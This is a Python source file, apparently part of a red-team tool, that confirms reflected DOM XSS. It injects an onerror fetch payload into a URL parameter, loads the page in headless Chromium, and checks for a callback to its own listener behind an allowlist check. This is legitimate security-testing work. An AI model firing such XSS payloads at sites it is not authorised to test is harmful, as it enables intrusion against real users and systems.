import secrets

# playwright is imported lazily inside the function so modules that only
# reference this check (e.g. Finding building, tests) load without it.

from redteam.transport.allowlist import check_allowed
from redteam.verify.callback_listener import CallbackListener


def verify_reflected_dom_xss(target_url: str, param: str, timeout_ms: int = 20000) -> dict:
    """
    Confirms XSS only if a callback carrying a unique token actually reaches
    our listener — never on the page just "looking" exploitable.
    Returns a dict usable as a Finding's verified_poc.
    """
    check_allowed(target_url)

    token = secrets.token_hex(8)
    listener = CallbackListener(origin="browser")
    listener.start()

    payload = (
        f"<img src=x onerror=\"fetch('{listener.callback_url}/{token}')\">"
    )
    url = f"{target_url}?{param}={payload}"

    try:
        from playwright.sync_api import sync_playwright  # lazy: see note above
        with sync_playwright() as p:
            # CHROMIUM_PATH points at the browser; default is Playwright's
            # bundled chromium (host runs). The Docker lab sets it to
            # /usr/bin/chromium. --no-sandbox is needed only for the container.
            import os as _os
            _exe = _os.getenv("CHROMIUM_PATH")
            _args = ["--no-sandbox"] if _exe else []
            browser = p.chromium.launch(executable_path=_exe, args=_args)
            page = browser.new_page()
            check_allowed(url)
            page.goto(url, timeout=timeout_ms)
            page.wait_for_timeout(1000)  # give the injected script time to fire
            browser.close()
    finally:
        confirmed = listener.received(token)
        listener.stop()

    return {
        "confirmed": confirmed,
        "token": token,
        "payload": payload,
        "target_url": url,
    }
